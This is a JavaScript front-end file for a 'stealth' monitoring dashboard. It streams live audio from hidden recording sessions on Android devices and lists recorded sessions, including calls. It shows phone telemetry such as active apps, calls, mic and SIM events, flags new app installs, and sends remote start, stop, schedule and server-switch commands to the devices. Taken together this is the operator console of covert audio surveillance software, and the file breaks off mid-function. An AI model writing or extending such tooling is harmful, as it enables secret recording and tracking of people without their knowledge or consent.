/**
 * hidden.js — Hidden Stealth Monitoring & Remote Control Center JS
 * Controls Live HLS player for hidden streams and remote device triggers.
 */

const API_LISTEN = '/api/v1/listen';
const API_DASHBOARD = '/api/v1/dashboard';
const POLL_INTERVAL = 4000;

const state = {
    sessions: [],
    dashboardSessions: [],
    currentSession: null,
    isPlaying: false,
    isLiveLock: true,
    deleteTargetId: null,
    deviceStatus: [],
    selectedSessions: new Set(),
    lastSessionsFingerprint: '',
    lastClientsKey: '',
    lastRemoteKey: '',
    telemetryByClient: {},
    incidentEvents: [],
    visualizerMode: 'wave',
    sessionSearchQuery: '',
    sessionStatusFilter: 'live',
    sessionOffset: 0,
    modalConfirmHandler: null,
    wsOpen: false,
    lastBgFetchAt: 0,
    lastTelemetryReceivedAt: 0,
    telemetryPreviewRawText: '',
    telemetryPreviewFilter: 'all',
    telemetryPreviewQuery: '',
};

const ui = {
    select: document.getElementById('session-select'),
    liveIndicator: document.getElementById('live-indicator'),
    trackName: document.getElementById('track-name'),
    trackMeta: document.getElementById('track-meta'),

    // Player
    audio: document.getElementById('audio-player'),
    btnPlay: document.getElementById('btn-play'),
    btnRewind: document.getElementById('btn-rewind'),
    btnJumpLive: document.getElementById('btn-jump-live'),
    iconPlay: document.getElementById('icon-play'),
    iconPause: document.getElementById('icon-pause'),
    speedSelect: document.getElementById('speed-select'),
    speedValue: document.getElementById('speed-value'),
    playerStateBadge: document.getElementById('player-state-badge'),
    telemetryTimeBadge: document.getElementById('telemetry-time-badge'),
    telemetryMainAppBadge: document.getElementById('telemetry-mainapp-badge'),
    telemetryLastBtnBadge: document.getElementById('telemetry-lastbtn-badge'),
    telemetryStopReasonBadge: document.getElementById('telemetry-stopreason-badge'),
    telemetryActiveAppBadge: document.getElementById('telemetry-activeapp-badge'),
    telemetryCallAppBadge: document.getElementById('telemetry-callapp-badge'),
    telemetryPostureBadge: document.getElementById('telemetry-posture-badge'),
    telemetryTempBadge: document.getElementById('telemetry-temp-badge'),
    telemetryMotionBadge: document.getElementById('telemetry-motion-badge'),
    telemetryScreenBadge: document.getElementById('telemetry-screen-badge'),
    telemetryPowerBadge: document.getElementById('telemetry-power-badge'),
    telemetryRingerBadge: document.getElementById('telemetry-ringer-badge'),
    telemetryDndBadge: document.getElementById('telemetry-dnd-badge'),
    telemetryVibBadge: document.getElementById('telemetry-vib-badge'),
    telemetryAudioBadge: document.getElementById('telemetry-audio-badge'),
    telemetryCallBadge: document.getElementById('telemetry-call-badge'),
    telemetryMicBadge: document.getElementById('telemetry-mic-badge'),
    telemetryBatteryBadge: document.getElementById('telemetry-battery-badge'),
    telemetryNetBadge: document.getElementById('telemetry-net-badge'),
    telemetryRouteBadge: document.getElementById('telemetry-route-badge'),
    latencyBadge: document.getElementById('latency-badge'),
    telemetryTargetChip: document.getElementById('telemetry-target-chip'),
    telemetryBatteryBar: document.getElementById('telemetry-battery-bar'),
    telemetryDbBar: document.getElementById('telemetry-db-bar'),
    telemetryStorageBadge: document.getElementById('telemetry-storage-badge'),
    telemetryHiddenBadge: document.getElementById('telemetry-hidden-badge'),

    // Channel Panner
    btnChanBoth: document.getElementById('btn-chan-both'),
    btnChanLeft: document.getElementById('btn-chan-left'),
    btnChanRight: document.getElementById('btn-chan-right'),
    btnNoiseSmooth: document.getElementById('btn-noise-smooth'),

    // Progress
    progressBar: document.getElementById('progress-bar-container'),
    progressFill: document.getElementById('progress-fill'),
    progressBuffer: document.getElementById('progress-buffer'),
    timeCurrent: document.getElementById('time-current'),
    timeTotal: document.getElementById('time-total'),

    // Visualizer
    canvas: document.getElementById('visualizer'),
    overlay: document.getElementById('visualizer-overlay'),

    // Stats
    statActive: document.getElementById('stat-active'),
    statInstalls: document.getElementById('stat-installs'),
    statSessions: document.getElementById('stat-sessions'),
    statChunks: document.getElementById('stat-chunks'),
    statDuration: document.getElementById('stat-duration'),
    statStorage: document.getElementById('stat-storage'),
    installAlertBanner: document.getElementById('install-alert-banner'),
    installAlertText: document.getElementById('install-alert-text'),
    btnCloseInstallAlert: document.getElementById('btn-close-install-alert'),

    // Dashboard List
    sessionList: document.getElementById('session-list'),
    sessionCount: document.getElementById('session-count'),
    btnRefresh: document.getElementById('btn-refresh'),
    clientFilter: document.getElementById('client-filter'),

    // Remote Control
    btnRemoteStart: document.getElementById('btn-remote-start'),
    btnRemoteStop: document.getElementById('btn-remote-stop'),
    btnToggleEco: document.getElementById('btn-toggle-eco'),
    btnToggleNoise: document.getElementById('btn-toggle-noise'),
    btnRemoteRestartStream: document.getElementById('btn-remote-restart-stream'),
    btnRemoteRestartApp: document.getElementById('btn-remote-restart-app'),
    remoteClientSelect: document.getElementById('remote-client-select'),
    remoteStartTime: document.getElementById('remote-start-time'),
    remoteWatchdogInterval: document.getElementById('remote-watchdog-interval'),
    remoteStopTime: document.getElementById('remote-stop-time'),
    btnRemoteSchedule: document.getElementById('btn-remote-schedule'),
    remoteServerUrlInput: document.getElementById('remote-server-url-input'),
    btnRemoteSwitchUrl: document.getElementById('btn-remote-switch-url'),
    telemetryEcoBadge: document.getElementById('telemetry-eco-badge'),
    telemetryNoiseBadge: document.getElementById('telemetry-noise-badge'),
    telemetryDeviceSelect: document.getElementById('telemetry-device-select'),

    tabAll: document.getElementById('tab-all'),
    tabPlayer: document.getElementById('tab-player'),
    tabDashboard: document.getElementById('tab-dashboard'),
    secPlayer: document.getElementById('sec-player'),
    secDashboard: document.getElementById('sec-dashboard'),
    secRemote: document.getElementById('sec-remote'),
    colLeft: document.getElementById('col-left'),
    colRight: document.getElementById('col-right'),
    gridContainer: document.getElementById('grid-container'),
    toastContainer: document.getElementById('toast-container'),

    // Modal
    modalOverlay: document.getElementById('modal-overlay'),
    modalSessionId: document.getElementById('modal-session-id'),
    modalCancel: document.getElementById('modal-cancel'),
    modalConfirm: document.getElementById('modal-confirm'),
    btnStealthLogout: document.getElementById('btn-stealth-logout'),
};

let hls = null;
let audioCtx = null;
let pannerNode = null;
let analyser = null;
let source = null;
let noiseFilterNodes = null;
let playerNoiseSmoothOn = localStorage.getItem('stealth_player_noise_smooth') === '1';
let animationId = null;
const selectedSessionIds = new Set();

function refreshTelemetryAgeAndDimming() {
    const ageBadge = document.getElementById('telemetry-age-badge');
    if (ageBadge && state.lastTelemetryReceivedAt > 0) {
        const diffSec = Math.max(0, Math.floor((Date.now() - state.lastTelemetryReceivedAt) / 1000));
        const ageTxt = diffSec < 60 ? `${diffSec}s ago` : `${Math.floor(diffSec / 60)}m ${diffSec % 60}s ago`;
        ageBadge.style.display = 'inline-flex';
        ageBadge.textContent = `⏱️ Last: ${ageTxt}`;
        ageBadge.className = diffSec >= 120
            ? 'status-badge status-badge--red'
            : (diffSec >= 30 ? 'status-badge status-badge--yellow' : 'status-badge status-badge--green');
    }

    const hud = document.getElementById('telemetry-hud-grid');
    if (hud) {
        hud.querySelectorAll('.status-badge').forEach((badge) => {
            const txt = (badge.textContent || '').trim();
            const isEmpty = /:\s*(--|--%|--°C|--s|None|Idle|Unknown)$/i.test(txt);
            badge.classList.toggle('status-badge--dim', isEmpty);
        });
    }
}

function updateMissionClock() {
    const el = document.getElementById('mission-clock');
    if (el) {
        try {
            el.textContent = 'IST ' + new Date().toLocaleTimeString('en-IN', {
                timeZone: 'Asia/Kolkata',
                hour12: false,
                hour: '2-digit',
                minute: '2-digit',
                second: '2-digit',
            });
        } catch { }
    }
    refreshTelemetryAgeAndDimming();
}

document.addEventListener('DOMContentLoaded', () => {
    bindEvents();
    initCollapsiblePanels();
    updateMissionClock();
    setInterval(() => {
        if (!document.hidden) updateMissionClock();
    }, 1000);
    fetchAllData();
    initWebSocket();
    setInterval(() => {
        if (document.hidden) return;
        // Adaptive fallback polling: slow to 15s when live WebSocket is open, 4s when disconnected
        const minGap = state.wsOpen ? 15000 : POLL_INTERVAL;
        if (Date.now() - (state.lastBgFetchAt || 0) >= minGap) {
            fetchAllData();
        }
    }, POLL_INTERVAL);
    document.addEventListener('visibilitychange', () => {
        if (!document.hidden) {
            updateMissionClock();
            fetchAllData();
        }
    });
});

function bindEvents() {
    ui.btnStealthLogout?.addEventListener('click', async () => {
        try {
            await fetch('/api/v1/auth/logout', { method: 'POST' });
        } catch (_) { }
        window.location.href = '/login';
    });

    ui.select?.addEventListener('change', (e) => loadSession(e.target.value));
    ui.btnPlay?.addEventListener('click', togglePlay);
    ui.btnRewind?.addEventListener('click', rewind15);
    ui.btnJumpLive?.addEventListener('click', jumpToLive);
    ui.btnRefresh?.addEventListener('click', () => {
        state.lastSessionsFingerprint = '';
        fetchAllData();
    });
    ui.btnCloseInstallAlert?.addEventListener('click', () => {
        if (ui.installAlertBanner) ui.installAlertBanner.style.display = 'none';
    });

    if (ui.progressBar) {
        ui.progressBar.addEventListener('click', seekAudio);
        ui.progressBar.style.cursor = 'pointer';
        const hoverTip = document.getElementById('progress-hover-tip');
        ui.progressBar.addEventListener('mousemove', (e) => {
            if (!hoverTip) return;
            const bounds = getSeekBounds();
            if (!bounds || bounds.end <= bounds.start) {
                hoverTip.style.display = 'none';
                return;
            }
            const rect = ui.progressBar.getBoundingClientRect();
            const pct = Math.max(0, Math.min(1, (e.clientX - rect.left) / rect.width));
            const targetSec = bounds.start + pct * (bounds.end - bounds.start);
            hoverTip.textContent = formatTime(targetSec);
            hoverTip.style.left = `${(pct * 100).toFixed(1)}%`;
            hoverTip.style.display = 'block';
        });
        ui.progressBar.addEventListener('mouseleave', () => {
            if (hoverTip) hoverTip.style.display = 'none';
        });
    }

    document.getElementById('btn-vis-wave')?.addEventListener('click', () => setVisualizerMode('wave'));
    document.getElementById('btn-vis-fft')?.addEventListener('click', () => setVisualizerMode('fft'));

    document.querySelectorAll('.remote-tab[data-rtab]').forEach((tabBtn) => {
        tabBtn.addEventListener('click', () => {
            const target = tabBtn.dataset.rtab || 'quick';
            document.querySelectorAll('.remote-tab[data-rtab]').forEach((b) => {
                const active = b === tabBtn;
                b.classList.toggle('active', active);
                b.setAttribute('aria-selected', active ? 'true' : 'false');
            });
            const quickPane = document.getElementById('remote-pane-quick');
            const advPane = document.getElementById('remote-pane-advanced');
            if (quickPane) quickPane.style.display = target === 'quick' ? 'block' : 'none';
            if (advPane) advPane.style.display = target === 'advanced' ? 'block' : 'none';
        });
    });

    document.getElementById('stealth-session-search')?.addEventListener('input', (e) => {
        state.sessionSearchQuery = (e.target.value || '').trim().toLowerCase();
        renderSessionsList();
    });

    document.querySelectorAll('#stealth-status-pills .status-pill-btn').forEach((btn) => {
        btn.addEventListener('click', () => {
            state.sessionStatusFilter = btn.dataset.status || 'live';
            state.sessionOffset = 0;
            state.sessionLimit = STEALTH_PAGE_SIZE;
            state.lastSessionsFingerprint = '';
            document.querySelectorAll('#stealth-status-pills .status-pill-btn').forEach((b) => {
                b.classList.toggle('active', b === btn);
            });
            fetchAllSessions();
        });
    });

    const syncOfflineBanner = () => {
        const banner = document.getElementById('network-offline-banner');
        if (banner) banner.classList.toggle('visible', navigator.onLine === false);
    };
    window.addEventListener('offline', syncOfflineBanner);
    window.addEventListener('online', () => {
        syncOfflineBanner();
        fetchAllData();
    });
    syncOfflineBanner();

    document.addEventListener('keydown', (e) => {
        const tag = (document.activeElement?.tagName || '').toUpperCase();
        if (tag === 'INPUT' || tag === 'TEXTAREA' || tag === 'SELECT' || document.activeElement?.isContentEditable) {
            if (e.key === 'Escape') document.activeElement.blur();
            return;
        }
        if (e.key === ' ') {
            if (state.currentSession) {
                e.preventDefault();
                togglePlay();
            }
        } else if (e.key === '[') {
            e.preventDefault();
            rewind15();
        } else if (e.key === 'l' || e.key === 'L') {
            e.preventDefault();
            jumpToLive();
        } else if (e.key === '/') {
            e.preventDefault();
            document.getElementById('livelog-search')?.focus();
        } else if (['1', '2', '3', '4', '5'].includes(e.key)) {
            const tabOrder = ['telemetry', 'device', 'issues', 'http', 'all'];
            const targetTab = tabOrder[parseInt(e.key, 10) - 1];
            const btn = document.querySelector(`#livelog-tabs .log-tab[data-tab="${targetTab}"]`);
            btn?.click();
        }
    });

    if (ui.speedSelect) {
        const onSpeedChange = (e) => applyPlaybackSpeed(e.target.value);
        ui.speedSelect.addEventListener('input', onSpeedChange);
        ui.speedSelect.addEventListener('change', onSpeedChange);
    }
    ui.speedValue?.addEventListener('click', () => applyPlaybackSpeed(1.0));

    if (ui.btnChanBoth) ui.btnChanBoth.addEventListener('click', () => setChannelPan(0, ui.btnChanBoth));
    if (ui.btnChanLeft) ui.btnChanLeft.addEventListener('click', () => setChannelPan(-1, ui.btnChanLeft));
    if (ui.btnChanRight) ui.btnChanRight.addEventListener('click', () => setChannelPan(1, ui.btnChanRight));
    if (ui.btnNoiseSmooth) {
        updatePlayerNoiseSmoothButton();
        ui.btnNoiseSmooth.addEventListener('click', togglePlayerNoiseSmooth);
    }

    if (ui.clientFilter) {
        ui.clientFilter.addEventListener('change', () => {
            state.sessionLimit = STEALTH_PAGE_SIZE;
            state.sessionOffset = 0;
            state.lastSessionsFingerprint = '';
            fetchAllSessions();
        });
    }

    document.getElementById('btn-stealth-prev-page')?.addEventListener('click', loadPrevStealthSessions);
    document.getElementById('btn-stealth-load-more')?.addEventListener('click', loadMoreStealthSessions);

    if (ui.btnRemoteStart) ui.btnRemoteStart.addEventListener('click', () => sendRemoteCommand('START'));
    if (ui.btnRemoteStop) ui.btnRemoteStop.addEventListener('click', () => sendRemoteCommand('STOP'));
    if (ui.btnToggleEco) ui.btnToggleEco.addEventListener('click', toggleEcoMode);
    if (ui.btnToggleNoise) ui.btnToggleNoise.addEventListener('click', toggleNoiseSuppression);
    if (ui.btnRemoteRestartStream) ui.btnRemoteRestartStream.addEventListener('click', () => sendRemoteRestart('stream'));
    if (ui.btnRemoteRestartApp) ui.btnRemoteRestartApp.addEventListener('click', () => sendRemoteRestart('app'));
    if (ui.btnRemoteSchedule) ui.btnRemoteSchedule.addEventListener('click', sendRemoteSchedule);
    if (ui.btnRemoteSwitchUrl) ui.btnRemoteSwitchUrl.addEventListener('click', sendRemoteSwitchUrl);
    if (ui.telemetryDeviceSelect) {
        ui.telemetryDeviceSelect.addEventListener('change', () => {
            const selectedCid = ui.telemetryDeviceSelect.value;
            loadTelemetryFiles(state.currentSession?.session_id || null, selectedCid);
            if (selectedCid) {
                const cached = state.telemetryByClient[selectedCid] || state.deviceStatus.find(d => d.client_id === selectedCid)?.last_telemetry;
                resetTelemetryHud(selectedCid);
                if (cached) handleLiveTelemetryMessage(cached, { fromSnapshot: true });
            }
        });
    }
    const telPreviewSearch = document.getElementById('telemetry-preview-search');
    if (telPreviewSearch) {
        telPreviewSearch.addEventListener('input', () => {
            state.telemetryPreviewQuery = (telPreviewSearch.value || '').trim().toLowerCase();
            renderTelemetryArchivePreview();
        });
    }
    const telPreviewFilters = document.getElementById('telemetry-preview-filters');
    if (telPreviewFilters) {
        telPreviewFilters.addEventListener('click', (e) => {
            const btn = e.target.closest('.tel-filter-pill');
            if (!btn) return;
            state.telemetryPreviewFilter = btn.dataset.tfilter || 'all';
            telPreviewFilters.querySelectorAll('.tel-filter-pill').forEach(b => b.classList.toggle('active', b === btn));
            renderTelemetryArchivePreview();
        });
    }
    initStealthLatencyControls();

    ui.tabAll?.addEventListener('click', () => setViewMode('all'));
    ui.tabPlayer?.addEventListener('click', () => setViewMode('player'));
    ui.tabDashboard?.addEventListener('click', () => setViewMode('dashboard'));

    ui.modalCancel?.addEventListener('click', closeModal);
    ui.modalConfirm?.addEventListener('click', confirmDelete);

    if (ui.audio) {
        ui.audio.addEventListener('play', () => {
            if (audioCtx && audioCtx.state === 'suspended') {
                audioCtx.resume().catch(() => {});
            }
            setPlayingState(true);
            if (ui.playerStateBadge) ui.playerStateBadge.textContent = 'State: Playing';
        });
        ui.audio.addEventListener('pause', () => {
            setPlayingState(false);
            if (ui.playerStateBadge) ui.playerStateBadge.textContent = 'State: Paused';
        });
        ui.audio.addEventListener('waiting', () => {
            if (ui.playerStateBadge) ui.playerStateBadge.textContent = 'State: Buffering...';
        });
        ui.audio.addEventListener('stalled', () => {
            if (ui.playerStateBadge) ui.playerStateBadge.textContent = 'State: Reconnecting...';
        });
        ui.audio.addEventListener('error', () => {
            if (ui.playerStateBadge) ui.playerStateBadge.textContent = 'State: Stream Error';
        });
        ui.audio.addEventListener('timeupdate', updateProgress);
    }
}

function applyPlaybackSpeed(rate) {
    const parsed = Number.isFinite(parseFloat(rate)) ? Math.min(2.0, Math.max(0.5, parseFloat(rate))) : 1.0;
    if (ui.audio) ui.audio.playbackRate = parsed;
    if (ui.speedSelect) ui.speedSelect.value = parsed.toFixed(1);
    if (ui.speedValue) ui.speedValue.textContent = `${parsed.toFixed(1)}x`;
}

function setViewMode(mode) {
    [ui.tabAll, ui.tabPlayer, ui.tabDashboard].forEach(btn => btn?.classList.remove('active'));

    if (mode === 'all') {
        ui.tabAll?.classList.add('active');
        // Clear inline display/columns so mobile CSS (display: contents + order) applies seamlessly
        if (ui.colLeft) ui.colLeft.style.display = '';
        if (ui.colRight) ui.colRight.style.display = '';
        if (ui.gridContainer) ui.gridContainer.style.gridTemplateColumns = '';
    } else if (mode === 'player') {
        ui.tabPlayer?.classList.add('active');
        if (ui.colLeft) ui.colLeft.style.display = 'flex';
        if (ui.colRight) ui.colRight.style.display = 'none';
        if (ui.gridContainer) ui.gridContainer.style.gridTemplateColumns = 'minmax(0, 1fr)';
    } else if (mode === 'dashboard') {
        ui.tabDashboard?.classList.add('active');
        if (ui.colLeft) ui.colLeft.style.display = 'none';
        if (ui.colRight) ui.colRight.style.display = 'flex';
        if (ui.gridContainer) ui.gridContainer.style.gridTemplateColumns = 'minmax(0, 1fr)';
    }
}

function initCollapsiblePanels() {
    document.querySelectorAll('.card-collapse-btn[data-collapse-card]').forEach((btn) => {
        btn.addEventListener('click', () => {
            const cardId = btn.dataset.collapseCard;
            const card = cardId ? document.getElementById(cardId) : null;
            if (!card) return;
            const collapsed = card.classList.toggle('is-collapsed');
            btn.setAttribute('aria-expanded', collapsed ? 'false' : 'true');
            btn.textContent = collapsed ? '▸ Open' : '▾ Hide';
        });
    });
    document.querySelectorAll('.card-collapse-btn[data-collapse-subpanel]').forEach((btn) => {
        btn.addEventListener('click', () => {
            const targetId = btn.dataset.collapseSubpanel;
            const target = targetId ? document.getElementById(targetId) : null;
            if (!target) return;
            const collapsed = target.classList.toggle('subpanel-collapsed');
            btn.setAttribute('aria-expanded', collapsed ? 'false' : 'true');
            btn.textContent = collapsed ? '▸ Open' : '▾ Hide';
        });
    });
}

async function fetchAllData() {
    state.lastBgFetchAt = Date.now();
    await Promise.all([fetchActiveSessions(), fetchStats(), fetchAllSessions(), fetchDeviceStatus(), fetchInstalls()]);
}

async function fetchInstalls() {
    try {
        const res = await fetch(`${API_DASHBOARD}/installs`);
        if (!res.ok) return;
        const data = await res.json();
        if (ui.statInstalls) {
            ui.statInstalls.textContent = data.total || 0;
        }
    } catch (e) {
        console.error('Installs fetch error:', e);
    }
}

function updateWsUplinkChip(label, mode) {
    const chip = document.getElementById('ws-uplink-chip');
    if (!chip) return;
    chip.textContent = label;
    chip.className = mode === 'live'
        ? 'ws-uplink-chip ws-uplink-chip--live'
        : (mode === 'warn' ? 'ws-uplink-chip ws-uplink-chip--warn' : 'ws-uplink-chip');
}

function initWebSocket() {
    const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
    const wsUrl = `${protocol}//${window.location.host}/ws/device?role=viewer&client_id=stealth_dashboard`;
    updateWsUplinkChip('● WS CONNECTING', 'warn');
    try {
        const ws = new WebSocket(wsUrl);
        ws.onopen = () => {
            state.wsOpen = true;
            updateWsUplinkChip('● WS LINK UP', 'live');
            console.log('[ws] Stealth dashboard connected to real-time events');
        };
        ws.onmessage = (event) => {
            try {
                const msg = JSON.parse(event.data);
                if (msg.type === 'new_install' && msg.data) {
                    handleNewInstallEvent(msg.data);
                } else if (msg.type === 'live_telemetry') {
                    handleLiveTelemetryMessage(msg);
                } else if (msg.type === 'button_action') {
                    applyMainControlTelemetry(msg);
                    if (msg.button) {
                        pushIncidentEvent(`MAIN_${msg.button}`, msg.clientId, false);
                        showToast(`🎮 ${msg.clientId}: Main App ${msg.button} clicked`, 'info');
                    }
                } else if (msg.type === 'auto_stop') {
                    applyMainControlTelemetry(msg);
                    pushIncidentEvent('AUTO-STOP', msg.clientId, true);
                    showToast(`⚠️ ${msg.clientId} AUTO-STOPPED (${msg.lastStopReason || 'Not User Click'})`, 'error');
                } else if (msg.type === 'command_ack') {
                    const activeTarget = ui.remoteClientSelect?.value;
                    if (!activeTarget || activeTarget === msg.clientId) {
                        setCommandPipeline('acked', msg.command || 'CMD', 'APK confirmed');
                    }
                } else if (msg.type === 'device_status_updated') {
                    state.lastRemoteKey = '';
                    fetchDeviceStatus();
                } else if (msg.type === 'device_boot') {
                    pushIncidentEvent('REBOOT', msg.clientId, false);
                    showToast(`📱 Device ${msg.clientId} rebooted & online!`, 'info');
                    fetchAllData();
                } else if (msg.type === 'device_online') {
                    pushIncidentEvent('ONLINE', msg.clientId, false);
                    showToast(`🟢 Device ${msg.clientId} is ONLINE (Standby Mode)`, 'info');
                    fetchAllData();
                } else if (msg.type === 'watchdog_activation') {
                    const actionLabels = {
                        started_recording: 'Started Recording',
                        already_running: 'Already Recording',
                        standby_alive: 'Standby Alive',
                    };
                    const act = actionLabels[msg.action] || 'Standby / Healthy';
                    pushIncidentEvent(`WD:${msg.action || 'OK'}`, msg.clientId, false);
                    showToast(`⏰ Watchdog: ${act} for ${msg.clientId}`, 'info');
                    fetchAllData();
                } else if (msg.type === 'config_updated' && msg.config) {
                    const activeTarget = ui.remoteClientSelect?.value;
                    if (!activeTarget || !msg.client_id || msg.client_id === activeTarget) {
                        if (msg.config.chunk_duration_sec) {
                            updateStealthLatencyUI(msg.config.chunk_duration_sec);
                        }
                        if (msg.config.telemetry_interval_sec !== undefined) {
                            updateStealthTelemetryFreqUI(msg.config.telemetry_interval_sec);
                        }
                    }
                } else if (msg.type === 'telemetry_file_uploaded') {
                    const who = msg.clientId || 'device';
                    showToast(`📁 Telemetry synced from ${who}: ${msg.filename}`, 'success');
                    const activeClient = ui.telemetryDeviceSelect?.value || state.currentSession?.client_name || '';
                    if (!activeClient || activeClient === msg.clientId || (msg.sessionId && state.currentSession?.session_id === msg.sessionId)) {
                        if (ui.telemetryDeviceSelect && !ui.telemetryDeviceSelect.value && msg.clientId) {
                            ui.telemetryDeviceSelect.value = msg.clientId;
                        }
                        loadTelemetryFiles(state.currentSession?.session_id || null, ui.telemetryDeviceSelect?.value || msg.clientId);
                    }
                } else if (msg.type === 'chat_message' && msg.message) {
                    handleIncomingChatMessageEvent(msg.message);
                } else if (msg.type === 'sim_event' && msg.data) {
                    handleIncomingSimEvent(msg.data);
                } else if (msg.type === 'sim_snapshot' && msg.data) {
                    handleIncomingSimSnapshot(msg.data);
                }
            } catch (e) { }
        };
        ws.onclose = () => {
            state.wsOpen = false;
            updateWsUplinkChip('● WS RETRYING', 'warn');
            setTimeout(initWebSocket, 4000);
        };
        ws.onerror = (e) => {
            state.wsOpen = false;
            updateWsUplinkChip('● WS ERR', 'warn');
            console.warn('[ws] Socket warning:', e);
        };
    } catch (err) {
        console.warn('Dashboard live WebSocket error:', err);
    }
}

function handleNewInstallEvent(data) {
    fetchInstalls();
    if (ui.installAlertBanner && ui.installAlertText) {
        const model = `${data.manufacturer || 'Android'} ${data.device_model || ''}`.trim();
        const os = data.os_version ? `(${data.os_version})` : '';
        ui.installAlertText.textContent = `New App Installation: ${model} ${os} just launched the app!`;
        ui.installAlertBanner.style.display = 'flex';
    }
    showToast(`🎉 New Device Installed: ${data.device_model || 'Device'}`, 'success');
}

async function fetchDeviceStatus() {
    try {
        const res = await fetch(`${API_DASHBOARD}/devices`);
        if (!res.ok) return;
        const data = await res.json();
        state.deviceStatus = data.devices || [];
        state.deviceStatus.forEach((d) => {
            if (d?.client_id && d?.last_telemetry) {
                state.telemetryByClient[d.client_id] = {
                    ...(state.telemetryByClient[d.client_id] || {}),
                    ...d.last_telemetry,
                    clientId: d.client_id,
                };
            }
        });
        updateRemoteSelectUI();
        renderFleetMatrix();
        const activeTarget = ui.remoteClientSelect?.value || state.currentSession?.client_name;
        const targetDev = activeTarget
            ? state.deviceStatus.find(d => d.client_id === activeTarget)
            : state.deviceStatus[0];
        if (targetDev?.last_telemetry && state.lastTelemetryReceivedAt === 0) {
            handleLiveTelemetryMessage(targetDev.last_telemetry, { fromSnapshot: true });
        } else if (targetDev?.last_telemetry) {
            applyMainControlTelemetry(targetDev.last_telemetry);
        } else if (targetDev?.client_id) {
            updateTelemetryTargetChip(targetDev.client_id);
        }
    } catch (e) {
        console.error('Device status fetch error:', e);
    }
}

async function fetchActiveSessions() {
    try {
        const res = await fetch(`${API_LISTEN}/active?type=hidden`);
        if (!res.ok) return;
        const data = await res.json();
        updateActiveSessions(data.sessions || []);
    } catch (e) {
        console.error('Active sessions fetch error:', e);
    }
}

function updateActiveSessions(sessions) {
    const prev = ui.select.value;
    state.sessions = sessions;

    ui.select.innerHTML = '';

    if (sessions.length === 0) {
        ui.select.innerHTML = '<option value="">No live hidden broadcasts right now</option>';
        ui.select.disabled = true;
    } else {
        sessions.forEach(s => {
            const opt = document.createElement('option');
            opt.value = s.session_id;
            const dev = s.device_info ? ` — ${s.device_info}` : '';
            opt.textContent = `🟢 ${s.client_name}${dev} (LIVE)`;
            ui.select.appendChild(opt);
        });
        ui.select.disabled = false;

        if (prev && sessions.find(s => s.session_id === prev)) {
            ui.select.value = prev;
        } else if (sessions.length === 1 && !state.currentSession) {
            ui.select.value = sessions[0].session_id;
            loadSession(sessions[0].session_id);
        }
    }
}

async function fetchStats() {
    try {
        const res = await fetch(`${API_DASHBOARD}/stats?type=hidden`);
        if (!res.ok) return;
        const data = await res.json();

        if (ui.statActive && ui.statActive.textContent !== String(data.active_sessions || 0)) {
            ui.statActive.textContent = data.active_sessions || 0;
        }
        if (ui.statSessions && ui.statSessions.textContent !== String(data.total_sessions || 0)) {
            ui.statSessions.textContent = data.total_sessions || 0;
        }
        if (ui.statChunks && ui.statChunks.textContent !== String(data.total_chunks || 0)) {
            ui.statChunks.textContent = data.total_chunks || 0;
        }
        if (ui.statDuration && ui.statDuration.textContent !== (data.total_duration_human || '00:00')) {
            ui.statDuration.textContent = data.total_duration_human || '00:00';
        }
        if (ui.statStorage && ui.statStorage.textContent !== (data.total_size_human || '0 B')) {
            ui.statStorage.textContent = data.total_size_human || '0 B';
        }
    } catch (e) {
        console.error('Stats fetch error:', e);
    }
}

const STEALTH_PAGE_SIZE = 3;

function computeSessionsFingerprint(sessions, filterVal, totalCount, hasMore, statusFilter, offset) {
    if (!sessions || sessions.length === 0) return `empty:${filterVal}:${statusFilter}:${offset}:${totalCount || 0}`;
    return `${filterVal}|${statusFilter}|${offset}|${totalCount || 0}|${hasMore ? 1 : 0}|` + sessions.map(s => `${s.session_id}:${s.status}:${s.total_chunks}:${s.total_duration}:${s.total_bytes}`).join(';');
}

async function fetchAllSessions() {
    try {
        const limit = STEALTH_PAGE_SIZE;
        const offset = Math.max(0, state.sessionOffset || 0);
        const filterVal = ui.clientFilter ? ui.clientFilter.value : '';
        const statusFilter = state.sessionStatusFilter || 'live';
        const params = new URLSearchParams({
            type: 'hidden',
            limit: String(limit),
            offset: String(offset),
            include_storage: '0',
        });
        if (filterVal) params.set('client', filterVal);
        if (statusFilter === 'live' || statusFilter === 'calls') {
            params.set('status', statusFilter);
        }

        const res = await fetch(`${API_DASHBOARD}/sessions?${params.toString()}`);
        if (!res.ok) return;
        const data = await res.json();
        const newSessions = data.sessions || [];
        state.totalSessions = typeof data.total === 'number' ? data.total : newSessions.length;
        state.hasMoreSessions = Boolean(data.has_more);
        if (newSessions.length === 0 && offset > 0 && state.totalSessions > 0) {
            state.sessionOffset = Math.max(0, Math.floor((state.totalSessions - 1) / STEALTH_PAGE_SIZE) * STEALTH_PAGE_SIZE);
            return fetchAllSessions();
        }
        if (Array.isArray(data.clients)) {
            state.allKnownClients = data.clients;
        }

        const fingerprint = computeSessionsFingerprint(newSessions, filterVal, state.totalSessions, state.hasMoreSessions, statusFilter, offset);

        state.dashboardSessions = newSessions;
        updateClientFilterUI(state.allKnownClients && state.allKnownClients.length > 0 ? state.allKnownClients : newSessions.map(s => s.client_name));
        updateRemoteSelectUI();

        if (fingerprint !== state.lastSessionsFingerprint) {
            state.lastSessionsFingerprint = fingerprint;
            renderSessionsList();
        } else {
            updateStealthPaginationUI();
        }
    } catch (e) {
        console.error('All sessions fetch error:', e);
    }
}

async function loadMoreStealthSessions() {
    if (state.isLoadingMore || !state.hasMoreSessions) return;
    state.isLoadingMore = true;
    const btn = document.getElementById('btn-stealth-load-more');
    if (btn) {
        btn.disabled = true;
        btn.textContent = 'Loading...';
    }
    try {
        state.sessionOffset = (state.sessionOffset || 0) + STEALTH_PAGE_SIZE;
        state.lastSessionsFingerprint = '';
        await fetchAllSessions();
    } finally {
        state.isLoadingMore = false;
        if (btn) btn.disabled = false;
        updateStealthPaginationUI();
    }
}

async function loadPrevStealthSessions() {
    if (state.isLoadingMore || (state.sessionOffset || 0) <= 0) return;
    state.isLoadingMore = true;
    try {
        state.sessionOffset = Math.max(0, (state.sessionOffset || 0) - STEALTH_PAGE_SIZE);
        state.lastSessionsFingerprint = '';
        await fetchAllSessions();
    } finally {
        state.isLoadingMore = false;
        updateStealthPaginationUI();
    }
}

function updateStealthPaginationUI() {
    const bar = document.getElementById('stealth-pagination');
    const info = document.getElementById('stealth-pagination-info');
    const prevBtn = document.getElementById('btn-stealth-prev-page');
    const nextBtn = document.getElementById('btn-stealth-load-more');
    if (!bar || !info || !nextBtn) return;

